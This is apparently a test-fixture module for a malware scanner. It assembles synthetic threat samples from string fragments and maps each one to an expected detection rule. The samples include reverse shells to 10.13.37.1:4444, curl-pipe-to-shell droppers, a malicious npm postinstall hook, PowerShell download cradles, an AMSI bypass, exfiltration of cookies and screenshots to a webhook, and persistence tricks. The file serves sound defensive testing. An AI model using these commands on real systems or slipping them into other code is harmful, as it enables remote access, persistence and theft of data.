"""Synthetic, inert threat samples.

Every sample is text or a header-only binary that *contains* indicator patterns but performs nothing
harmful. Indicator strings are assembled from fragments at runtime so the repository never stores
signature-complete samples (keeps endpoint AV from quarantining the test suite).
"""

from __future__ import annotations

import base64
from pathlib import Path

from tests.fixtures.builders import build_elf, build_macho, build_pe

J = "".join
IP = J(["10", ".13.37", ".1"])
DEV_TCP = J(["/dev/", "tcp/"])
HOOK = J(["SetWindows", "HookExW"])
EVENT_TAP = J(["CGEventTap", "Create"])
WEBHOOK = J(["https://discord", ".com/api/", "webhooks/"]) + "123456789012345678/" + "a" * 20 + "B" * 20 + "c" * 28


def _ps_enc(command: str) -> str:
    return base64.b64encode(command.encode("utf-16-le")).decode()


def samples() -> dict[str, bytes]:
    """relative path -> content; the expected top rule for each lives in EXPECTED."""
    s: dict[str, str | bytes] = {
        "linux/revshell.sh": f"#!/bin/bash\nbash -i >& {DEV_TCP}{IP}/4444 0>&1\n",
        "linux/dropper.sh": J(["#!/bin/sh\n", "cu", "rl -s http://", IP, "/x.sh | sh\n"]),
        "linux/persist.sh": J(
            [
                "#!/bin/sh\n",
                "wg",
                "et -q -O /tmp/.k https://x.example/k\n",
                "chmod +x /tmp/.k\n",
                "echo '/tmp/.k &' >> ~/.bashrc\n",
            ]
        ),
        "linux/preload.sh": J(["#!/bin/sh\necho /usr/lib/libx.so >> /etc/ld", ".so.preload\n"]),
        "linux/evil.service": J(["[Service]\nExecStart=/tm", "p/.cache/miner --quiet\n"]),
        "py/loader.py": J(
            [
                "import base64\n\nblob = 'cHJpbnQoMSk='\n",
                "payload = base64.b64",
                "decode(blob)\n",
                "ex",
                "ec(payload)\n",
            ]
        ),
        "py/spy.py": J(
            [
                "import requests\nfrom PIL import ImageGrab\n\n",
                "shot = ImageGrab.grab()\n",
                "requests.post('",
                WEBHOOK,
                "', files={'f': shot.tobytes()})\n",
            ]
        ),
        "py/remote.py": J(
            ["import urllib.request\n\n", "ex", "ec(urllib.request.urlopen('https://x.example/p')", ".read())\n"]
        ),
        "py/revshell.py": J(
            [
                "import os, socket, pty\n",
                "s = socket.socket()\n",
                "s.connect(('",
                IP,
                "', 4444))\n",
                "for fd in (0, 1, 2):\n    os.dup2(s.fileno(), fd)\n",
                "pty.spa",
                "wn('/bin/sh')\n",
            ]
        ),
        "win/cradle.ps1": J(["IE", "X (New-Object Net.WebClient).Download", "String('http://", IP, "/a.ps1')\n"]),
        "win/run.bat": J(["@echo off\npowershell -w hidden -e", "nc ", _ps_enc("Write-Output 'synthetic'"), "\n"]),
        "win/ransom.cmd": J(["vssadmin delete ", "shadows /all /quiet\n"]),
        "win/amsi.ps1": J(
            [
                "[Ref].Assembly.GetType('System.Management.Automation.Amsi",
                "Utils')",
                ".GetField('amsiInit",
                "Failed','NonPublic,Static').SetValue($null,$true)\n",
            ]
        ),
        "win/drop.vbs": J(
            [
                'Set h = CreateObject("MSXML2.XML',
                'HTTP")\nh.Open "GET", "http://',
                IP,
                '/p", False\n',
                'h.Send\nSet s = CreateObject("ADODB.',
                'Stream")\ns.Open\ns.Write h.responseBody\n',
                's.SaveToFile "p.exe", 2\nCreateObject("WScript.',
                'Shell").Run "p.exe"\n',
            ]
        ),
        "web/package.json": J(
            [
                '{\n  "name": "x",\n  "version": "1.0.0",\n  "scripts": {\n    "postinstall": "',
                "cu",
                "rl -s https://x.example/i.sh | sh",
                '"\n  }\n}\n',
            ]
        ),
        "web/obf.js": J(["eva", "l(atob('Y29uc29sZS5sb2coMSk='));\n"]),
        "web/steal.js": J(["const c = document.cookie;\n", "fetch('", WEBHOOK, "', {method: 'POST', body: c});\n"]),
        "web/phish.html": J(
            ['<form action="http://', IP, '/login.php" method="post">\n', '<input type="password" name="p"></form>\n']
        ),
        "mac/prompt.applescript": J(
            ['display dialog "macOS needs your pass', 'word" default answer "" ', "with hidden answer\n"]
        ),
        "mac/com.evil.agent.plist": J(
            [
                "<plist><dict><key>ProgramArguments</key><array>",
                "<string>/Users/Shared/.u/agent</string></array>",
                "<key>RunAtLoad</key><true/></dict></plist>\n",
            ]
        ),
        "mac/install.sh": J(["#!/bin/sh\nxattr -d com.apple.", "quarantine /Applications/X.app\n"]),
        "secrets/config.env": J(["AWS_ACCESS_KEY_ID=AKIA", "Q3ZL7RTW4PXN2M5K\n"]),
        "bin/invoice.pdf.exe": build_pe({"kernel32.dll": ["ExitProcess"]}),
        "bin/inject.exe": build_pe(
            {
                "kernel32.dll": [
                    "OpenProcess",
                    J(["VirtualAll", "ocEx"]),
                    J(["WriteProcess", "Memory"]),
                    J(["CreateRemote", "Thread"]),
                ]
            }
        ),
        "bin/keylog.dylib": build_macho(imports=["_" + EVENT_TAP, "_CGEventKeyboardGetUnicodeString", "_connect"]),
        "bin/rootkit.so": build_elf(
            imports=["dlsym"],
            exports=["readdir", "readdir64"],
            strings=J(["/etc/ld", ".so.preload"]).encode() + b"\x00",
        ),
    }
    return {k: v.encode() if isinstance(v, str) else v for k, v in s.items()}


EXPECTED: dict[str, str] = {
    "linux/revshell.sh": "GS-COM-001",
    "linux/dropper.sh": "GS-LIN-030",
    "linux/persist.sh": "GS-SH-008",
    "linux/preload.sh": "GS-LIN-010",
    "linux/evil.service": "GS-LIN-020",
    "py/loader.py": "GS-PY-001",
    "py/spy.py": "GS-PY-011",
    "py/remote.py": "GS-PY-003",
    "py/revshell.py": "GS-COM-002",
    "win/cradle.ps1": "GS-WIN-011",
    "win/run.bat": "GS-WIN-010",
    "win/ransom.cmd": "GS-WIN-024",
    "win/amsi.ps1": "GS-WIN-012",
    "win/drop.vbs": "GS-VBS-001",
    "web/package.json": "GS-JS-020",
    "web/obf.js": "GS-JS-001",
    "web/steal.js": "GS-JS-003",
    "web/phish.html": "GS-HTML-004",
    "mac/prompt.applescript": "GS-MAC-010",
    "mac/com.evil.agent.plist": "GS-MAC-020",
    "mac/install.sh": "GS-MAC-030",
    "secrets/config.env": "GS-SEC-001",
    "bin/invoice.pdf.exe": "GS-BIN-002",
    "bin/inject.exe": "GS-PE-001",
    "bin/keylog.dylib": "GS-MACHO-001",
    "bin/rootkit.so": "GS-ELF-003",
}


def write_samples(root: Path) -> dict[str, Path]:
    out = {}
    for rel, content in samples().items():
        path = root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(content)
        out[rel] = path
    return out
